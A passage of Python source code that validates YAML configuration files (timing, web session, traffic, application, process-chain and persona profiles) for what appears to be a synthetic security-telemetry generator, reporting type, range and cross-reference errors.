                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "ssh_authentication.public_key_penalty_ms must be a mapping",
                )
            )
        else:
            for key_type, penalty in key_penalties.items():
                validate_ssh_range(f"ssh_authentication.public_key_penalty_ms.{key_type}", penalty)

    startup_module_timing = timing_profiles_data.get("windows_startup_modules", {})
    if not isinstance(startup_module_timing, dict):
        result.issues.append(
            Issue(
                "ERROR",
                "timing_profiles.yaml",
                "windows_startup_modules must be a mapping",
            )
        )
    else:
        initial_delay = startup_module_timing.get("initial_delay_us")
        inter_load_gap = startup_module_timing.get("inter_load_gap_us")
        for field_name, bounds in (
            ("initial_delay_us", initial_delay),
            ("inter_load_gap_us", inter_load_gap),
        ):
            if not isinstance(bounds, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"windows_startup_modules.{field_name} must be a mapping",
                    )
                )
                continue
            min_value = bounds.get("min")
            max_value = bounds.get("max")
            if not isinstance(min_value, int) or isinstance(min_value, bool) or min_value <= 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"windows_startup_modules.{field_name}.min must be a positive integer",
                    )
                )
            if not isinstance(max_value, int) or isinstance(max_value, bool) or max_value <= 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"windows_startup_modules.{field_name}.max must be a positive integer",
                    )
                )
            if (
                isinstance(min_value, int)
                and not isinstance(min_value, bool)
                and isinstance(max_value, int)
                and not isinstance(max_value, bool)
                and max_value < min_value
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"windows_startup_modules.{field_name}.max must be >= min",
                    )
                )
        if isinstance(inter_load_gap, dict):
            median = inter_load_gap.get("median")
            sigma = inter_load_gap.get("sigma")
            if not isinstance(median, int) or isinstance(median, bool) or median <= 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        "windows_startup_modules.inter_load_gap_us.median must be a positive integer",
                    )
                )
            if (
                not isinstance(sigma, int | float)
                or isinstance(sigma, bool)
                or not math.isfinite(float(sigma))
                or not 0.05 <= float(sigma) <= 3.0
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        "windows_startup_modules.inter_load_gap_us.sigma must be finite and between 0.05 and 3.0",
                    )
                )
            gap_min = inter_load_gap.get("min")
            gap_max = inter_load_gap.get("max")
            if (
                isinstance(median, int)
                and not isinstance(median, bool)
                and isinstance(gap_min, int)
                and not isinstance(gap_min, bool)
                and isinstance(gap_max, int)
                and not isinstance(gap_max, bool)
                and not gap_min <= median <= gap_max
            ):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        "windows_startup_modules.inter_load_gap_us.median must be within min/max",
                    )
                )

    endpoint_clock = timing_profiles_data.get("endpoint_clock", {})
    if not isinstance(endpoint_clock, dict):
        result.issues.append(
            Issue("ERROR", "timing_profiles.yaml", "endpoint_clock must be a mapping")
        )
    else:
        profiles = endpoint_clock.get("profiles")
        if not isinstance(profiles, dict) or not profiles:
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "endpoint_clock.profiles must be a non-empty mapping",
                )
            )
        elif "complete" not in profiles:
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    'endpoint_clock.profiles must include "complete"',
                )
            )
        if isinstance(profiles, dict):
            for profile_name, profile_data in profiles.items():
                if not isinstance(profile_data, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "timing_profiles.yaml",
                            f'Endpoint clock profile "{profile_name}" must be a mapping',
                        )
                    )
                    continue
                for os_name in ("windows", "linux", "macos"):
                    # Existing two-platform overlays retain their zero-clock Mac fallback.
                    if os_name == "macos" and os_name not in profile_data:
                        continue
                    os_profile = profile_data.get(os_name)
                    if not isinstance(os_profile, dict):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"endpoint_clock.profiles.{profile_name}.{os_name} must be a mapping",
                            )
                        )
                        continue
                    for field_name, minimum, maximum in (
                        ("host_offset_ms", -300_000, 300_000),
                        ("host_drift_ppm", -500, 500),
                    ):
                        bounds = os_profile.get(field_name)
                        if not isinstance(bounds, dict):
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "timing_profiles.yaml",
                                    "endpoint_clock.profiles."
                                    f"{profile_name}.{os_name}.{field_name} must be a mapping",
                                )
                            )
                            continue
                        min_value = bounds.get("min")
                        max_value = bounds.get("max")
                        if type(min_value) is not int or min_value < minimum:
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "timing_profiles.yaml",
                                    "endpoint_clock.profiles."
                                    f"{profile_name}.{os_name}.{field_name}.min must be an integer >= {minimum}",
                                )
                            )
                        if type(max_value) is not int or max_value > maximum:
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "timing_profiles.yaml",
                                    "endpoint_clock.profiles."
                                    f"{profile_name}.{os_name}.{field_name}.max must be an integer <= {maximum}",
                                )
                            )
                        if (
                            type(min_value) is int
                            and type(max_value) is int
                            and max_value < min_value
                        ):
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "timing_profiles.yaml",
                                    "endpoint_clock.profiles."
                                    f"{profile_name}.{os_name}.{field_name}.max must be >= min",
                                )
                            )
    spacing = timing_profiles_data.get("windows_event_time", {}).get("collision_spacing", {})
    if not isinstance(spacing, dict):
        result.issues.append(
            Issue(
                "ERROR",
                "timing_profiles.yaml",
                "windows_event_time.collision_spacing must be a mapping",
            )
        )
    else:
        _spacing_minimums = {
            "near_zero_until": 0,
            "near_gap_min_us": 1,
            "near_gap_max_us": 1,
            "large_gap_min_ms": 1,
            "large_gap_max_ms": 1,
        }
        for field_name, minimum in _spacing_minimums.items():
            value = spacing.get(field_name)
            if not isinstance(value, int) or value < minimum:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "timing_profiles.yaml",
                        f"windows_event_time.collision_spacing.{field_name} must be an integer >= {minimum}",
                    )
                )
        if (
            isinstance(spacing.get("near_gap_min_us"), int)
            and isinstance(spacing.get("near_gap_max_us"), int)
            and spacing["near_gap_max_us"] < spacing["near_gap_min_us"]
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "windows_event_time.collision_spacing.near_gap_max_us must be >= near_gap_min_us",
                )
            )
        if (
            isinstance(spacing.get("large_gap_min_ms"), int)
            and isinstance(spacing.get("large_gap_max_ms"), int)
            and spacing["large_gap_max_ms"] < spacing["large_gap_min_ms"]
        ):
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "windows_event_time.collision_spacing.large_gap_max_ms must be >= large_gap_min_ms",
                )
            )

    sensor_timing = timing_profiles_data.get("network_sensor_observation", {})
    if not isinstance(sensor_timing, dict):
        result.issues.append(
            Issue("ERROR", "timing_profiles.yaml", "network_sensor_observation must be a mapping")
        )
    else:
        default_profile = sensor_timing.get("default_profile")
        profiles = sensor_timing.get("profiles")
        if not isinstance(default_profile, str) or not default_profile:
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "network_sensor_observation.default_profile must be a non-empty string",
                )
            )
        if not isinstance(profiles, dict) or not profiles:
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    "network_sensor_observation.profiles must be a non-empty mapping",
                )
            )
        elif isinstance(default_profile, str) and default_profile not in profiles:
            result.issues.append(
                Issue(
                    "ERROR",
                    "timing_profiles.yaml",
                    f'network_sensor_observation.default_profile "{default_profile}" is not defined',
                )
            )
        if isinstance(profiles, dict):
            for profile_name, profile_data in profiles.items():
                if not isinstance(profile_data, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "timing_profiles.yaml",
                            f'Network sensor profile "{profile_name}" must be a mapping',
                        )
                    )
                    continue
                sensor_ranges = {
                    "clock_offset_us": (-1_000_000, "clock_skew_us", True),
                    "clock_drift_ppm": (-500, None, False),
                    "route_delay_us": (0, "path_delay_us", True),
                    "event_jitter_us": (-1_000_000, None, False),
                }
                for field_name, (minimum, legacy_name, required) in sensor_ranges.items():
                    bounds = profile_data.get(field_name)
                    if bounds is None and legacy_name is not None:
                        bounds = profile_data.get(legacy_name)
                    if bounds is None and not required:
                        continue
                    if not isinstance(bounds, dict):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"network_sensor_observation.profiles.{profile_name}.{field_name} must be a mapping",
                            )
                        )
                        continue
                    min_value = bounds.get("min")
                    max_value = bounds.get("max")
                    if not isinstance(min_value, int) or min_value < minimum:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"network_sensor_observation.profiles.{profile_name}.{field_name}.min must be an integer >= {minimum}",
                            )
                        )
                    if not isinstance(max_value, int) or max_value > 1_000_000:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"network_sensor_observation.profiles.{profile_name}.{field_name}.max must be an integer <= 1000000",
                            )
                        )
                    if (
                        isinstance(min_value, int)
                        and isinstance(max_value, int)
                        and max_value < min_value
                    ):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"network_sensor_observation.profiles.{profile_name}.{field_name}.max must be >= min",
                            )
                        )
                capture_loss = profile_data.get("capture_loss")
                if capture_loss is not None and not isinstance(capture_loss, dict):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "timing_profiles.yaml",
                            f"network_sensor_observation.profiles.{profile_name}.capture_loss must be a mapping",
                        )
                    )
                elif isinstance(capture_loss, dict):
                    for probability_field in ("probability", "min_fraction", "max_fraction"):
                        value = capture_loss.get(probability_field, 0.0)
                        if (
                            not isinstance(value, (int, float))
                            or isinstance(value, bool)
                            or not 0.0 <= float(value) <= 1.0
                        ):
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "timing_profiles.yaml",
                                    f"network_sensor_observation.profiles.{profile_name}.capture_loss.{probability_field} must be between 0 and 1",
                                )
                            )
                    max_missed = capture_loss.get("max_missed_bytes", 0)
                    if not isinstance(max_missed, int) or max_missed < 0:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "timing_profiles.yaml",
                                f"network_sensor_observation.profiles.{profile_name}.capture_loss.max_missed_bytes must be an integer >= 0",
                            )
                        )

    # Check 8: Orphaned site maps
    for domain in site_domains - dns_domain_set:
        result.issues.append(
            Issue("WARNING", "site_maps.yaml", f'Domain "{domain}" not found in dns_registry')
        )
    for domain in site_referenced_hosts - dns_domain_set:
        result.issues.append(
            Issue(
                "WARNING",
                "site_maps.yaml",
                f'Referenced host "{domain}" not found in dns_registry',
            )
        )

    # Checks 9-10: Missing proxy templates / site maps for web/saas domains
    web_saas_domains = {
        entry["domain"] for entry in domains if set(entry.get("tags", [])) & {"web", "saas"}
    }
    for domain in web_saas_domains - proxy_domains:
        result.issues.append(
            Issue(
                "INFO",
                "dns_registry.yaml",
                f'Domain "{domain}" (web/saas) has no proxy_uri_templates entry',
            )
        )

    for domain in web_saas_domains - site_domains:
        result.issues.append(
            Issue(
                "INFO", "dns_registry.yaml", f'Domain "{domain}" (web/saas) has no site_maps entry'
            )
        )


def _validate_web_profiles(
    *,
    is_safe_http_header_value: Callable[[str], bool],
    is_safe_http_method: Callable[[str], bool],
    is_safe_http_path: Callable[[str], bool],
    is_safe_mime_type: Callable[[str], bool],
    result: ValidationResult,
    web_session_profiles_data: dict[str, Any],
) -> None:
    """Validate web profiles in the established diagnostic order."""
    # --- Inbound web visitor profile integrity ---
    web_visitor_classes = web_session_profiles_data.get("visitor_classes", {})
    web_ua_pools = web_session_profiles_data.get("user_agent_pools", {})
    if not isinstance(web_visitor_classes, dict) or not web_visitor_classes:
        result.issues.append(
            Issue("ERROR", "web_session_profiles.yaml", "visitor_classes must be a mapping")
        )
    if not isinstance(web_ua_pools, dict) or not web_ua_pools:
        result.issues.append(
            Issue("ERROR", "web_session_profiles.yaml", "user_agent_pools must be a mapping")
        )
    if isinstance(web_ua_pools, dict):
        for pool_name, user_agents in web_ua_pools.items():
            if not isinstance(user_agents, list) or not user_agents:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'User-Agent pool "{pool_name}" must be a non-empty list',
                    )
                )
                continue
            for index, user_agent in enumerate(user_agents):
                if not is_safe_http_header_value(user_agent):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "web_session_profiles.yaml",
                            f'User-Agent pool "{pool_name}" entry {index} must be a non-empty single-line string',
                        )
                    )
    if isinstance(web_visitor_classes, dict) and isinstance(web_ua_pools, dict):
        for class_name, class_data in web_visitor_classes.items():
            if not isinstance(class_data, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'Visitor class "{class_name}" must be a mapping',
                    )
                )
                continue
            if class_data.get("kind") not in {"session", "requests"}:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'Visitor class "{class_name}" kind must be "session" or "requests"',
                    )
                )
            weight = class_data.get("weight")
            if not isinstance(weight, int | float) or isinstance(weight, bool) or weight <= 0:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'Visitor class "{class_name}" weight must be positive',
                    )
                )
            pool_name = class_data.get("user_agent_pool")
            if not isinstance(pool_name, str) or pool_name not in web_ua_pools:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'Visitor class "{class_name}" references missing user_agent_pool "{pool_name}"',
                    )
                )
            referenced_pool_names = {pool_name} if isinstance(pool_name, str) else set()
            by_os = class_data.get("user_agent_pool_by_os")
            if by_os is not None and not isinstance(by_os, dict):
                result.issues.append(
                    Issue(
                        "ERROR",
                        "web_session_profiles.yaml",
                        f'Visitor class "{class_name}" user_agent_pool_by_os must be a mapping',
                    )
                )
            if isinstance(by_os, dict):
                for os_name, os_pool in by_os.items():
                    if not isinstance(os_name, str) or not isinstance(os_pool, str):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" user_agent_pool_by_os must map strings to strings',
                            )
                        )
                        continue
                    if os_pool not in web_ua_pools:
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" references missing OS user_agent_pool "{os_pool}"',
                            )
                        )
                    else:
                        referenced_pool_names.add(os_pool)
            role_values = class_data.get("source_role_any")
            source_roles = (
                {str(role).lower() for role in role_values}
                if isinstance(role_values, list)
                else set()
            )
            kube_roles = {"kubernetes", "k8s", "kubelet", "container", "container_runtime"}
            if class_name == "health_check" and not source_roles & kube_roles:
                for referenced_pool_name in sorted(referenced_pool_names):
                    user_agents = web_ua_pools.get(referenced_pool_name)
                    if not isinstance(user_agents, list):
                        continue
                    for user_agent in user_agents:
                        if isinstance(user_agent, str) and "kube-probe" in user_agent.lower():
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "web_session_profiles.yaml",
                                    'Visitor class "health_check" may use kube-probe only with '
                                    "a Kubernetes-scoped source_role_any",
                                )
                            )
            if class_data.get("kind") == "requests":
                request_count = class_data.get("request_count")
                if (
                    not isinstance(request_count, list)
                    or len(request_count) != 2
                    or not all(isinstance(value, int) and value > 0 for value in request_count)
                    or request_count[1] < request_count[0]
                ):
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "web_session_profiles.yaml",
                            f'Visitor class "{class_name}" request_count must be [min, max] positive integers',
                        )
                    )
                requests = class_data.get("requests")
                if not isinstance(requests, list) or not requests:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "web_session_profiles.yaml",
                            f'Visitor class "{class_name}" requests must be a non-empty list',
                        )
                    )
                    continue
                for index, request in enumerate(requests):
                    if not isinstance(request, dict):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" request {index} must be a mapping',
                            )
                        )
                        continue
                    for required in ("path", "method", "status", "type"):
                        if required not in request:
                            result.issues.append(
                                Issue(
                                    "ERROR",
                                    "web_session_profiles.yaml",
                                    f'Visitor class "{class_name}" request {index} missing "{required}"',
                                )
                            )
                    if not is_safe_http_path(request.get("path")):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" request {index} path must be a single-line path starting with "/"',
                            )
                        )
                    if not is_safe_http_method(request.get("method")):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" request {index} method must be a supported single-line HTTP method',
                            )
                        )
                    status = request.get("status")
                    if (
                        not isinstance(status, int)
                        or isinstance(status, bool)
                        or not 100 <= status <= 599
                    ):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" request {index} status must be an integer from 100 to 599',
                            )
                        )
                    if not is_safe_mime_type(request.get("type")):
                        result.issues.append(
                            Issue(
                                "ERROR",
                                "web_session_profiles.yaml",
                                f'Visitor class "{class_name}" request {index} type must be a single-line MIME type',
                            )
                        )


def _validate_traffic_profiles(
    *,
    all_dns_tags: set[str],
    personas_dir: Path,
    process_net_data: dict[str, Any],
    result: ValidationResult,
    tls_realism_data: dict[str, Any],
    traffic_data: dict[str, Any],
) -> tuple[list[dict[str, Any]], set[str], dict[str, Any]]:
    """Validate traffic profiles in the established diagnostic order."""
    # --- Checks 11-13: Traffic Profile Integrity ---
    role_traffic = traffic_data.get("role_traffic", {})
    persona_traffic = traffic_data.get("persona_traffic", {})

    # Collect all dns_tags used in traffic profiles
    all_traffic_entries = []
    for _role_name, role_data in role_traffic.items():
        for direction in ["outbound", "inbound"]:
            entries = role_data.get(direction, []) if isinstance(role_data, dict) else []
            all_traffic_entries.extend(entries)
    for _persona_name, persona_entries in persona_traffic.items():
        if isinstance(persona_entries, dict):
            for direction in ["outbound", "inbound"]:
                all_traffic_entries.extend(persona_entries.get(direction, []))
        elif isinstance(persona_entries, list):
            all_traffic_entries.extend(persona_entries)

    # Check 11: Orphaned dns_tags
    for entry in all_traffic_entries:
        for tag in entry.get("dns_tags", []):
            if tag not in all_dns_tags:
                result.issues.append(
                    Issue(
                        "WARNING",
                        "traffic_profiles.yaml",
                        f'dns_tag "{tag}" not used by any domain in dns_registry',
                    )
                )
    for entry in process_net_data:
        for tag in entry.get("dns_tags", []):
            if tag not in all_dns_tags:
                result.issues.append(
                    Issue(
                        "WARNING",
                        "process_network_map.yaml",
                        f'dns_tag "{tag}" not used by any domain in dns_registry',
                    )
                )
    tls_destination_profiles = tls_realism_data.get("destinations", {}).get("profiles", [])
    for profile in tls_destination_profiles:
        for tag in profile.get("dns_tags", []):
            if tag not in all_dns_tags:
                result.issues.append(
                    Issue(
                        "WARNING",
                        "tls_realism.yaml",
                        f'tls destination profile "{profile.get("name", "")}" references '
                        f'dns_tag "{tag}" not used by any domain in dns_registry',
                    )
                )
        for override in profile.get("os_overrides", {}).values():
            if not isinstance(override, dict):
                continue
            for tag in override.get("dns_tags", []):
                if tag not in all_dns_tags:
                    result.issues.append(
                        Issue(
                            "WARNING",
                            "tls_realism.yaml",
                            f'tls destination profile "{profile.get("name", "")}" references '
                            f'override dns_tag "{tag}" not used by any domain in dns_registry',
                        )
                    )

    # Check 12: Orphaned persona_traffic keys
    persona_names = _get_persona_names(personas_dir)
    for persona_name in persona_traffic:
        if persona_name not in persona_names and not persona_name.startswith("_"):
            result.issues.append(
                Issue(
                    "WARNING",
                    "traffic_profiles.yaml",
                    f'persona_traffic key "{persona_name}" has no matching persona file',
                )
            )

    # Check 13: Missing required fields in connection entries
    for entry in all_traffic_entries:
        for field_name in ["role", "port", "weight"]:
            if field_name not in entry and entry.get("proto") != "icmp":
                result.issues.append(
                    Issue(
                        "ERROR",
                        "traffic_profiles.yaml",
                        f"Connection entry missing required field: {field_name}",
                    )
                )
    return all_traffic_entries, persona_names, persona_traffic


def _validate_applications(
    *,
    catalog_data: dict[str, Any],
    persona_names: set[str],
    result: ValidationResult,
) -> list[dict[str, Any]]:
    """Validate applications in the established diagnostic order."""
    # --- Checks 14-17: Application Catalog Integrity ---
    apps = catalog_data.get("applications", [])
    seen_app_ids: set[str] = set()
    all_app_ids: set[str] = set()

    for app in apps:
        app_id = app.get("id", "")

        # Check 14: Duplicate app IDs
        if app_id in seen_app_ids:
            result.issues.append(
                Issue("ERROR", "application_catalog.yaml", f'Duplicate app id "{app_id}"')
            )
        seen_app_ids.add(app_id)
        all_app_ids.add(app_id)

        # Check 15: Orphaned persona references
        for persona in app.get("personas", []):
            if persona not in persona_names and persona != "default":
                result.issues.append(
                    Issue(
                        "WARNING",
                        "application_catalog.yaml",
                        f'App "{app_id}" references persona "{persona}" with no matching file',
                    )
                )

        # Check: system_types values are valid
        _VALID_SYSTEM_TYPES = {"workstation", "server", "domain_controller"}
        for st in app.get("system_types", []):
            if st not in _VALID_SYSTEM_TYPES:
                result.issues.append(
                    Issue(
                        "ERROR",
                        "application_catalog.yaml",
                        f'App "{app_id}" has invalid system_type "{st}" (valid: {sorted(_VALID_SYSTEM_TYPES)})',
                    )
                )

        # Check 16-17: Image paths
        for os_name, platform in app.get("platforms", {}).items():
            image_path = platform.get("image_path", "")
            if not image_path:
                # Check 16: Missing image path
                result.issues.append(
                    Issue(
                        "ERROR",
                        "application_catalog.yaml",
                        f'App "{app_id}" missing image_path for {os_name}',
                    )
                )
            elif "/" not in image_path and "\\" not in image_path:
                # Check 17: Bare filename
                result.issues.append(
                    Issue(
                        "WARNING",
                        "application_catalog.yaml",
                        f'App "{app_id}" has bare filename image_path for {os_name}: "{image_path}"',
                    )
                )
            for template in platform.get("command_templates", []):
                if "{{{{" in template or "}}}}" in template:
                    result.issues.append(
                        Issue(
                            "ERROR",
                            "application_catalog.yaml",
                            f'App "{app_id}" command template for {os_name} contains '
                            "escaped literal braces that would leak into rendered command lines",
                        )
                    )
    return apps


def _validate_process_chains(
    *,
    apps: list[dict[str, Any]],
    process_net_data: dict[str, Any],
    result: ValidationResult,
    spawn_data: dict[str, Any],
    sys_proc_data: dict[str, Any],
) -> None:
    """Validate process chains in the established diagnostic order."""
    from evidenceforge.generation.activity.application_catalog import child_image_from_command

    # --- Checks 18-20: Process Chain ---
    # Collect all exe basenames from spawn rules
    spawn_children: set[str] = set()
    for os_rules in [spawn_data.get(platform, {}) for platform in ("windows", "linux", "macos")]:
        for _parent, parent_data in os_rules.items():
            if isinstance(parent_data, dict):
                for child in parent_data.get("children", []):
                    spawn_children.add(child)

    # Collect all exe basenames from app catalog
    catalog_exes: set[str] = set()
    persona_exes: set[str] = set()
    for app in apps:
        for platform_name, platform in app.get("platforms", {}).items():
            image_path = platform.get("image_path", "")
            if image_path:
                basename = image_path.rsplit("\\", 1)[-1].rsplit("/", 1)[-1]
                catalog_exes.add(basename)
                if app.get("personas"):
                    persona_exes.add(basename)
                for command in platform.get("children", ()):
                    child_image = child_image_from_command(platform_name, command, image_path)
                    basename = child_image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1]
                    catalog_exes.add(basename)

    # sys_proc_data loaded above via overlay-aware loader
    system_exes: set[str] = set()
    if sys_proc_data:
        for task in sys_proc_data.get("scheduled_tasks", []):
            image = task.get("image", "")
            if image:
                system_exes.add(image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1])
        for role_data in sys_proc_data.get("system_services", {}).values():
            if isinstance(role_data, list):
                for proc in role_data:
                    image = proc.get("image", "")
                    if image:
                        system_exes.add(image.rsplit("\\", 1)[-1].rsplit("/", 1)[-1])
        # system_binaries section: explicit exe name → path mappings
        for os_binaries in sys_proc_data.get("system_binaries", {}).values():
            if isinstance(os_binaries, list):
                for entry in os_binaries:
                    exe = entry.get("exe", "")
                    if exe:
                        system_exes.add(exe)

    known_exes = catalog_exes | system_exes
    # Case-insensitive lookup for Windows exe matching
    known_exes_lower = {e.lower() for e in known_exes}

    # Check 18: Orphaned spawn rule children (case-insensitive)
    for child in spawn_children:
        if child.lower() not in known_exes_lower:
            result.issues.append(
                Issue(
                    "WARNING",
                    "spawn_rules.yaml",
                    f'Child "{child}" not found in application_catalog or system_processes',
                )
            )

    # Check 19: Missing spawn rules (apps not in any spawn rule, case-insensitive)
    spawn_all_entries: set[str] = set()
    for os_rules in [spawn_data.get(platform, {}) for platform in ("windows", "linux", "macos")]:
        spawn_all_entries.update(os_rules.keys())
        for parent_data in os_rules.values():
            if isinstance(parent_data, dict):
                spawn_all_entries.update(parent_data.get("children", []))
    spawn_all_entries_lower = {e.lower() for e in spawn_all_entries}

    # Catalog-only service identities are available for reference validation,
    # but empty persona eligibility does not promise baseline spawning.
    for exe in sorted(persona_exes):
        if exe.lower() not in spawn_all_entries_lower:
            result.issues.append(
                Issue(
                    "INFO",
                    "application_catalog.yaml",
                    f'App exe "{exe}" not listed in any spawn rule',
                )
            )

    # Check 20: Orphaned process_network_map entries (case-insensitive)
    pnm_exes: set[str] = set()
    if isinstance(process_net_data, list):
        for mapping in process_net_data:
            pnm_exes.update(mapping.get("exe", []))
    for exe in pnm_exes:
        if exe.lower() not in known_exes_lower:
            result.issues.append(
                Issue(
                    "WARNING",
                    "process_network_map.yaml",
                    f'Exe "{exe}" not found in application_catalog or system_processes',
                )
            )


def _validate_personas(
    *,
    apps: list[dict[str, Any]],
    persona_names: set[str],
    persona_traffic: dict[str, Any],
    result: ValidationResult,
) -> list[dict[str, Any]]:
    """Validate personas in the established diagnostic order."""
    # --- Checks 22-25: Persona Integrity ---
    # Validate MERGED persona data (package + overlay) so partial overlay
    # personas that modify a few fields don't fail for missing required fields.
    # Check 21 (filename/name mismatch) removed — not applicable with merged data.
    from evidenceforge.utils.personas import load_builtin_personas

    all_merged_personas = load_builtin_personas()
    for persona in all_merged_personas:
        name = persona.get("name", "<unnamed>")

        # Check 22: Missing required fields
        for req_field in REQUIRED_PERSONA_FIELDS:
            if req_field not in persona:
                result.issues.append(
                    Issue("ERROR", f"persona:{name}", f"Missing required field: {req_field}")
                )

        # Check 23: Invalid risk_profile
        risk = persona.get("risk_profile", "")
        if risk and risk not in VALID_RISK_PROFILES:
            result.issues.append(
                Issue("ERROR", f"persona:{name}", f'Invalid risk_profile: "{risk}"')
            )

        # Check 24: Invalid browsing_intensity
        intensity = persona.get("browsing_intensity", "")
        if intensity and intensity not in VALID_BROWSING_INTENSITIES:
            result.issues.append(
                Issue("ERROR", f"persona:{name}", f'Invalid browsing_intensity: "{intensity}"')
            )

    # Check 25: Phantom personas (referenced but no file)
    all_referenced_personas: set[str] = set()
    for app in apps:
        all_referenced_personas.update(app.get("personas", []))
    for persona_name in persona_traffic:
        all_referenced_personas.add(persona_name)
    all_referenced_personas.discard("default")
    # Underscore-prefixed names are internal profiles, not actual personas
    all_referenced_personas = {p for p in all_referenced_personas if not p.startswith("_")}

    for persona in all_referenced_personas - persona_names:
        result.issues.append(
            Issue(
                "WARNING",
                "application_catalog/traffic_profiles",
                f'Persona "{persona}" referenced but no persona file exists',
            )
        )
    return all_merged_personas


def _validate_reachability(
    *,
    all_dns_tags: set[str],
    all_traffic_entries: list[dict[str, Any]],
    apps: list[dict[str, Any]],
    domains: list[dict[str, Any]],
    persona_names: set[str],
    process_net_data: dict[str, Any],
    result: ValidationResult,
) -> None:
    """Validate reachability in the established diagnostic order."""
    # --- Checks 28-30: Defined But Unreachable ---

    # Collect all dns_tags referenced by generation config. Traffic profiles
    # drive role/persona baseline traffic; process_network_map drives
    # process-correlated external app traffic (for example Teams→M365).
    all_traffic_dns_tags: set[str] = set()
    for entry in all_traffic_entries:
        all_traffic_dns_tags.update(entry.get("dns_tags", []))
    for entry in process_net_data:
        all_traffic_dns_tags.update(entry.get("dns_tags", []))

    # Check 28: DNS tags on domains that no generation config references
    # Tags that reach domains through other mechanisms (not dns_tags):
    #   cdn — loaded as subresources via site_maps
    #   internal — reached via role-based connections (database, file_server, etc.)
    _TAGS_REACHED_WITHOUT_DNS_TAGS = {"cdn", "internal"}
    for tag in all_dns_tags - _TAGS_REACHED_WITHOUT_DNS_TAGS:
        if tag not in all_traffic_dns_tags:
            domains_with_tag = [e["domain"] for e in domains if tag in e.get("tags", [])]
            if domains_with_tag:
                example = domains_with_tag[0]
                count = len(domains_with_tag)
                result.issues.append(
                    Issue(
                        "INFO",
                        "dns_registry.yaml",
                        f'Tag "{tag}" used by {count} domain(s) (e.g., "{example}") but no generation config references it via dns_tags — these domains will never receive traffic',
                    )
                )

    # Check 29: Personas not in any application's personas list
    all_app_personas: set[str] = set()
    for app in apps:
        all_app_personas.update(app.get("personas", []))
    for persona in persona_names:
        if persona not in all_app_personas and "default" not in all_app_personas:
            result.issues.append(
                Issue(
                    "INFO",
                    f"personas/{persona}.yaml",
                    f'Persona "{persona}" is not in any application\'s personas list — this persona will never spawn user apps',
                )
            )

    # Check 30: Bash command roles with no matching persona
    # Special keys that aren't persona roles:
    #   common — shared commands for all roles
    #   params — placeholder pools for template resolution
    #   keyboard_adjacency — typo model data
    #   workflow_model/workflows — role-specific command sequence model
    #   dba, webadmin, security — sub-role pools mapped from personas by _get_role_pool()
    _BASH_SPECIAL_KEYS = {
        "common",
        "params",
        "keyboard_adjacency",
        "typo_model",
        "workflow_model",
        "workflows",
        "package_manager_model",
        "storyline_friction",
        "dba",
        "webadmin",
        "security",
        "help_desk_server",
    }
    from evidenceforge.generation.activity.bash_commands import load_bash_commands

    bash_data = load_bash_commands()
    if bash_data:
        typo_model = bash_data.get("typo_model", {})
        if not isinstance(typo_model, dict):
            result.issues.append(
                Issue("ERROR", "bash_commands.yaml", "typo_model must be a mapping")
            )
        else:
